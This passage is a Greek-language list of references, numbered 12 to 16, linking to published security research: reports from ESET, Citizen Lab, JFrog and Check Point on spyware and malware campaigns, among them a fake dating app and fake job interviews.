- [12] [Έρωτας; Στην πραγματικότητα: ψεύτικη εφαρμογή γνωριμιών χρησιμοποιήθηκε ως δόλωμα σε στοχευμένη εκστρατεία λογισμικού κατασκοπείας στο Πακιστάν](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [IoC και δείγματα του ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Αποκαλύπτοντας το AdFection: πώς η Discover-Tech μετέτρεψε τις στοχευμένες διαφημίσεις σε δίαυλο διανομής εμπορικού λογισμικού κατασκοπείας μηδενικού κλικ](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Έρευνα Ασφαλείας της JFrog - Contagious Interview - Μία συνέντευξη μακριά από τη μόλυνση](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research - Δεν είναι χρυσός ό,τι λάμπει](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
